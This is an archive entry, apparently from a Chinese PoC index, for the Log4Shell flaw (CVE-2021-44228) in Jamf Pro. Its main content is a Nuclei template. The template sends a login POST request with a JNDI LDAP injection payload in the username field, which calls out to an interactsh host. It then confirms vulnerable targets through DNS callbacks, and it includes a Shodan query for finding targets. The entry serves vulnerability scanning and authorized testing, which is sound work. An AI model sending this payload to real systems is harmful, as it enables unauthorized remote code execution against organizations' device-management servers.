---
title: 'jamf-log4j-rce: JamF (Log4j) - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: jamf
product: Jamf Log4j
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jamf/jamf-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/D40KXSfIzwmwQ8UbxgvXlBd7gGvbNemcyFZaRq2flvx_FTqUxMRpmz5Ruk3_WoytN9fkyC0A4wvMVkB9ZahBFVxnedAGQCq8Zis
references:
- https://www.jamf.com/blog/protect-your-organization-against-log4j-java-based-exploit/
- https://macmule.com/2021/12/11/jamf-pro-and-log4shell-cve-2021-44228/
- https://community.jamf.com/general-discussions-2/rce-0-day-exploit-found-in-log4j-26190
- https://derflounder.wordpress.com/2021/12/13/remediating-log4shell-on-jamf-pro/
- https://community.jamf.com/general-discussions-2/log4j-vulnerability-26224
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/mobileiron/mobileiron-log4j-rce.yaml
- https://cve.imfht.com/poc_detail/2947ac5ae2de482512e8449677a9460e24a8b650
- https://www.sysdig.com/blog/exploit-detect-mitigate-log4j-cve
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://logging.apache.org/log4j/2.x/security.html
---

# jamf-log4j-rce: JamF (Log4j) - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D40KXSfIzwmwQ8UbxgvXlBd7gGvbNemcyFZaRq2flvx_FTqUxMRpmz5Ruk3_WoytN9fkyC0A4wvMVkB9ZahBFVxnedAGQCq8Zis) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jamf Log4j
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JamF is susceptible to remote code execution via the Apache log4j library. Apache Log4j2 2.0-beta9 through 2.15.0 (excluding security releases 2.12.2, 2.12.3, and 2.3.1) JNDI features used in configuration, log messages, and parameters do not protect against attacker-controlled LDAP and other JNDI-related endpoints. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled. From log4j 2.15.0, this behavior has been disabled by default. From version 2.16.0 (along with 2.12.2, 2.12.3, and 2.3.1), this functionality has been completely removed. Note that this vulnerability is specific to log4j-core and does not affect log4net, log4cxx, or other Apache Logging Services projects.

## PoC

```yaml
id: jamf-log4j-rce

info:
  name: JamF (Log4j) - Remote Code Execution
  author: pdteam
  severity: critical
  description: |
    JamF is susceptible to remote code execution via the Apache log4j library. Apache Log4j2 2.0-beta9 through 2.15.0 (excluding security releases 2.12.2, 2.12.3, and 2.3.1) JNDI features used in configuration, log messages, and parameters do not protect against attacker-controlled LDAP and other JNDI-related endpoints. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled. From log4j 2.15.0, this behavior has been disabled by default. From version 2.16.0 (along with 2.12.2, 2.12.3, and 2.3.1), this functionality has been completely removed. Note that this vulnerability is specific to log4j-core and does not affect log4net, log4cxx, or other Apache Logging Services projects.
  reference:
    - https://github.com/random-robbie/jamf-log4j
    - https://community.connection.com/what-is-jamf/
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
    cpe: cpe:2.3:a:jamf:self_service:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"JamF"
    product: self_service
    vendor: jamf
  tags: cve,cve2021,rce,jndi,log4j,jamf,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded

        username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/test}&password=

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<title>Jamf Pro Login</title>'

      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a00473045022100b51527434d71d4271d6dae3c47f840ba9cb11a63e4f239cae5ae852047e9e57a02205a82c49dd11af643bde557a918ad460f6229507bb3ce3ebfdf69654e1154d272:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jamf-log4j-rce-jamf-log4j-remote-code-execution.yaml`](../../pocs/2025/2025_jamf-log4j-rce-jamf-log4j-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jamf/jamf-log4j-rce.yaml
- https://www.jamf.com/blog/protect-your-organization-against-log4j-java-based-exploit/
- https://macmule.com/2021/12/11/jamf-pro-and-log4shell-cve-2021-44228/
- https://community.jamf.com/general-discussions-2/rce-0-day-exploit-found-in-log4j-26190
- https://derflounder.wordpress.com/2021/12/13/remediating-log4shell-on-jamf-pro/
- https://community.jamf.com/general-discussions-2/log4j-vulnerability-26224
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/mobileiron/mobileiron-log4j-rce.yaml
- https://cve.imfht.com/poc_detail/2947ac5ae2de482512e8449677a9460e24a8b650
- https://www.sysdig.com/blog/exploit-detect-mitigate-log4j-cve
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://logging.apache.org/log4j/2.x/security.html
